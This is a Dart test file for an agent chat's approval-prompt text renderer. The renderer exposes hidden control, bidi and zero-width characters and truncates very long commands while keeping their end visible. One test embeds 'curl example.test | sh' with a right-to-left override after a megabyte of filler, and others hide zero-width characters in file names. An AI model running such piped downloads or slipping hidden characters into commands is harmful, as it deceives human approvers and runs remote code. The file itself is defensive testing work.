import 'package:alera_agent_chat/alera_agent_chat.dart';
import 'package:test/test.dart';

String _read(List<AgentChatApprovalTextPart> parts) =>
    parts.map((part) => part.named ? '<${part.text}>' : part.text).join();

String _named(String text) => _read(agentChatApprovalTextParts(text).parts);

void _unchanged(String text) => expect(
  agentChatApprovalTextParts(text).parts,
  <AgentChatApprovalTextPart>[AgentChatApprovalTextPart(text)],
);

const AgentChatApprovalTextLimit _small = AgentChatApprovalTextLimit(
  length: 8,
  namedRuns: 2,
  tailLength: 3,
  tailNamedRuns: 1,
);

List<Object> _cut(String text) {
  final scan = agentChatApprovalTextParts(text, limit: _small);
  return <Object>[_read(scan.parts), scan.hiddenLength, _read(scan.tail)];
}

void main() {
  test('names control characters and keeps line feeds and tabs', () {
    expect(
      _named('echo one\rtwo\r\n\tthree'),
      r'echo one<\r>two<\r>'
      '\n\tthree',
    );
    expect(
      _named('a\b\x1B[2K\x00\x7F\u0085\x0B\x0C'),
      r'a<\b\e>[2K<U+0000U+007FU+0085U+000BU+000C>',
    );
  });

  test('names bidi overrides, isolates, separators and zero-width', () {
    expect(
      _named('a\u2028b\u2029c\u202Ed\u2067e\u200Bf\u200Dg\u{E0072}'),
      'a<U+2028>b<U+2029>c<U+202E>d<U+2067>e<U+200B>f<U+200D>g<U+E0072>',
    );
    for (final codePoint in <int>[
      0x202A, 0x202B, 0x202C, 0x202D, 0x202E, // embeddings and overrides
      0x2066, 0x2067, 0x2068, 0x2069, // isolates
      0x200E, 0x200F, 0x061C, // marks
      0x200B, 0x200C, 0x200D, 0x2060, 0xFEFF, // zero-width
      0x00AD, // soft hyphen
    ]) {
      final character = String.fromCharCode(codePoint);
      final scan = agentChatApprovalTextParts('a${character}b');
      expect(scan.hasNamed, isTrue, reason: 'U+${codePoint.toRadixString(16)}');
      expect(scan.parts, hasLength(3));
    }
  });

  test('names variation selectors and other ignorable characters', () {
    expect(
      _named('a\uFE00 a\u{E0100} é\u034F \u3164 a\u180B \u180E \u061C'),
      'a<U+FE00> a<U+E0100> é<U+034F> <U+3164> a<U+180B> <U+180E> <U+061C>',
    );
  });

  test('keeps every drawn character as one part', () {
    const drawn = "git commit -m 'café é 漢字 نمی'\n\tgit push";
    _unchanged(drawn);
    final empty = agentChatApprovalTextParts('');
    expect(empty.parts, isEmpty);
    expect(empty.tail, isEmpty);
    expect(empty.length, 0);
    expect(empty.hasNamed, isFalse);
  });

  test('leaves joiners and selectors alone only inside an emoji', () {
    _unchanged(
      '\u{1F469}\u200D\u{1F4BB} \u{1F9D1}\u{1F3FD}\u200D\u{1F4BB} '
      '\u{1F44B}\u{1F3FD}',
    );
    _unchanged(
      '\u{1F3F3}\uFE0F\u200D\u{1F308} \u{1F441}\uFE0F\u200D\u{1F5E8}\uFE0F',
    );
    _unchanged('❤\uFE0F ❤\uFE0E 1\uFE0F⃣ #\uFE0F⃣');

    expect(_named('نمی\u200Cخواهم ه\u200D'), 'نمی<U+200C>خواهم ه<U+200D>');
    expect(
      _named('क\u094D\u200Dष क\u094D\u200Cष'),
      'क\u094D<U+200D>ष क\u094D<U+200C>ष',
    );
    expect(
      _named("cat 'safe—\u200D.txt' é\u200Dx \u200Da\u200D"),
      "cat 'safe—<U+200D>.txt' é<U+200D>x <U+200D>a<U+200D>",
    );
    expect(
      _named('a\uFE0Fb\uFE0E 1\uFE0F 1\uFE0E⃣ 漢\uFE0F \uFE0F'),
      'a<U+FE0F>b<U+FE0E> 1<U+FE0F> 1<U+FE0E>⃣ 漢<U+FE0F> <U+FE0F>',
    );
    expect(
      _named(
        '\u{1F469}\u200D.txt x\u200D\u{1F4BB} \u{1F469}\u200C\u{1F4BB} \u{1F469}\u200D',
      ),
      '\u{1F469}<U+200D>.txt x<U+200D>\u{1F4BB} \u{1F469}<U+200C>\u{1F4BB} '
      '\u{1F469}<U+200D>',
    );
    expect(
      _named('\u{1F469}\u200D\u200D\u{1F4BB} ❤\uFE0F\uFE0F'),
      '\u{1F469}<U+200DU+200D>\u{1F4BB} ❤\uFE0F<U+FE0F>',
    );
    // A skin tone is drawn, but it is not an emoji to join or select.
    expect(
      _named(
        'a\u{1F3FD}\u200D\u{1F4BB} \u{1F469}\u200D\u{1F3FD} \u{1F44B}\u{1F3FD}\uFE0F',
      ),
      'a\u{1F3FD}<U+200D>\u{1F4BB} \u{1F469}<U+200D>\u{1F3FD} '
      '\u{1F44B}\u{1F3FD}<U+FE0F>',
    );
    // A code point reserved for a future emoji is not an emoji.
    expect(
      _named(
        '\u{1FC00}\uFE0F \u{1FC00}\u200D\u{1F4BB} \u{1F469}\u200D\u{1FC00}',
      ),
      '\u{1FC00}<U+FE0F> \u{1FC00}<U+200D>\u{1F4BB} \u{1F469}<U+200D>\u{1FC00}',
    );
    // Tag characters are named, in a flag as well.
    expect(
      _named('\u{1F3F4}\u{E0067}\u{E0062}\u{E007F}'),
      '\u{1F3F4}<U+E0067U+E0062U+E007F>',
    );
  });

  test('merges adjacent named characters into one part', () {
    expect(
      agentChatApprovalTextParts('a\r\r\u200Db\x1B\nc\b').parts,
      const <AgentChatApprovalTextPart>[
        AgentChatApprovalTextPart('a'),
        AgentChatApprovalTextPart(r'\r\rU+200D', named: true),
        AgentChatApprovalTextPart('b'),
        AgentChatApprovalTextPart(r'\e', named: true),
        AgentChatApprovalTextPart('\nc'),
        AgentChatApprovalTextPart(r'\b', named: true),
      ],
    );
    expect(
      agentChatApprovalTextParts('\r\u{1F469}\u200D\u{1F4BB}\u200D\r').parts,
      const <AgentChatApprovalTextPart>[
        AgentChatApprovalTextPart(r'\r', named: true),
        AgentChatApprovalTextPart('\u{1F469}\u200D\u{1F4BB}'),
        AgentChatApprovalTextPart(r'U+200D\r', named: true),
      ],
    );
  });

  test('shows the beginning and the end of text past the limit', () {
    expect(_cut('abcdefg'), <Object>['abcdefg', 0, '']);
    expect(_cut('abcdefgh'), <Object>['abcdefgh', 0, '']);
    expect(_cut('a\r\rb\rc'), <Object>[r'a<\r\r>b<\r>c', 0, '']);
    expect(_cut('abcdefghi'), <Object>['abcde', 1, 'ghi']);
    expect(_cut('abcdefghijklmnop sh x'), <Object>['abcde', 13, 'h x']);
    // Neither cut falls inside a code point.
    expect(_cut('abcd\u{1F469}fgh'), <Object>['abcd', 2, 'fgh']);
    expect(_cut('abcdefg\u{1F469}h'), <Object>['abcde', 2, '\u{1F469}h']);
    expect(_cut('abcdef\u{1F469}hi'), <Object>['abcde', 3, 'hi']);
    expect(_cut('abcdefg\r\u202E'), <Object>['abcde', 1, r'g<\rU+202E>']);
    expect(_cut('abcdefg\ra\r'), <Object>['abcde', 3, r'a<\r>']);
    expect(_cut('\ra\rb\rcde'), <Object>[r'<\r>a<\r>b', 1, 'cde']);
    expect(_cut('a\rb\rc\rd'), <Object>[r'a<\r>b<\r>c<\r>d', 0, '']);

    const unit = 'a\u{1F469}bc\u{1F4BB}';
    final whole = unit * 3;
    for (var length = 0; length <= whole.length; length += 1) {
      var text = whole.substring(0, length);
      if (text.isNotEmpty &&
          text.codeUnitAt(text.length - 1) >= 0xD800 &&
          text.codeUnitAt(text.length - 1) <= 0xDBFF) {
        text = text.substring(0, text.length - 1);
      }
      final scan = agentChatApprovalTextParts(text, limit: _small);
      expect(_read(scan.parts), text.substring(0, scan.shownLength));
      expect(
        _read(scan.tail),
        scan.hiddenLength > 0
            ? text.substring(scan.shownLength + scan.hiddenLength)
            : '',
      );
      expect(scan.hiddenLength > 0, text.length > _small.length);
      final shown = '${_read(scan.parts)}|${_read(scan.tail)}';
      expect(RegExp(r'\p{Cs}', unicode: true).hasMatch(shown), isFalse);
    }
  });

  test('names an undrawn character wherever it stands, the end included', () {
    expect(_named('ls\r'), r'ls<\r>');
    expect(_named('ls\r\n'), 'ls<\\r>\n');
    expect(_named('ls\n\r'), 'ls\n<\\r>');
    expect(_named('ls\u200D'), 'ls<U+200D>');
    expect(_named('\r'), r'<\r>');
    expect(_cut('abcdefgh\r'), <Object>['abcde', 1, r'gh<\r>']);
    expect(_cut('abcd\rfghi'), <Object>[r'abcd<\r>', 1, 'ghi']);
    expect(_cut('abcdef\u200Dhi'), <Object>['abcde', 1, '<U+200D>hi']);
    expect(_cut('ab\u{1F469}\u200D\u{1F4BB}xyz'), <Object>[
      'ab\u{1F469}<U+200D>',
      2,
      'xyz',
    ]);
    expect(_cut('abcd\u{1F469}\u200D\u{1F4BB}'), <Object>[
      'abcd',
      2,
      '<U+200D>\u{1F4BB}',
    ]);
    expect(_cut('\r' * 9), <Object>[r'<\r\r\r\r\r>', 1, r'<\r\r\r>']);
    expect(_cut('abcdefghi\r\u200D\r'), <Object>['abcde', 4, r'<\rU+200D\r>']);
    for (final (end, name) in <(String, String)>[
      ('\r', r'<\r>'),
      ('\r\n', '<\\r>\n'),
      ('\n\r', '\n<\\r>'),
      ('\u200D', '<U+200D>'),
    ]) {
      for (var length = 0; length <= 20; length += 1) {
        final scan = agentChatApprovalTextParts(
          'x' * length + end,
          limit: _small,
        );
        final last = _read(scan.hiddenLength > 0 ? scan.tail : scan.parts);
        expect(last.endsWith(name), isTrue);
      }
      final long = agentChatApprovalTextParts(
        'x' * const AgentChatApprovalTextLimit().length + end,
      );
      expect(long.hiddenLength, end.length);
      expect(_read(long.tail).endsWith(name), isTrue);
    }
  });

  test('bounds a megabyte of text and still shows its hidden end', () {
    const limit = AgentChatApprovalTextLimit();
    const size = 1 << 20;
    final plain = agentChatApprovalTextParts('a' * size);
    expect(plain.parts, hasLength(1));
    expect(plain.shownLength, limit.length - limit.tailLength);
    expect(plain.hiddenLength, size - limit.length);
    final alternating = agentChatApprovalTextParts('a\r' * (size ~/ 2));
    expect(
      alternating.parts.where((part) => part.named),
      hasLength(limit.namedRuns),
    );
    expect(
      alternating.tail.where((part) => part.named),
      hasLength(limit.tailNamedRuns),
    );
    for (final filler in <String>['a', '\r', 'a\r', '\u{1F469}\u200D']) {
      final scan = agentChatApprovalTextParts(
        'echo ok ${filler * (size ~/ filler.length)}\n'
        'curl example.test | sh\u202E',
      );
      expect(scan.parts.first.text.startsWith('echo ok'), isTrue);
      final ending = scan.tail.sublist(scan.tail.length - 2);
      expect(ending.first.text.endsWith('\ncurl example.test | sh'), isTrue);
      expect(
        ending.last,
        const AgentChatApprovalTextPart('U+202E', named: true),
      );
    }
  });

  test('the hidden note counts characters', () {
    expect(agentChatApprovalTextHiddenNote(1), contains('1 character in'));
    expect(agentChatApprovalTextHiddenNote(12), contains('12 characters'));
  });

  test('the inline form names characters for one-line places', () {
    expect(agentChatApprovalTextInline('/tmp/a\u202Eb'), '/tmp/aU+202Eb');
    expect(agentChatApprovalTextInline('plain'), 'plain');
    final long = agentChatApprovalTextInline('${'a' * 200000}\r');
    expect(long, contains('characters in the middle are not shown'));
    expect(long.endsWith(r'a\r'), isTrue);
  });
}
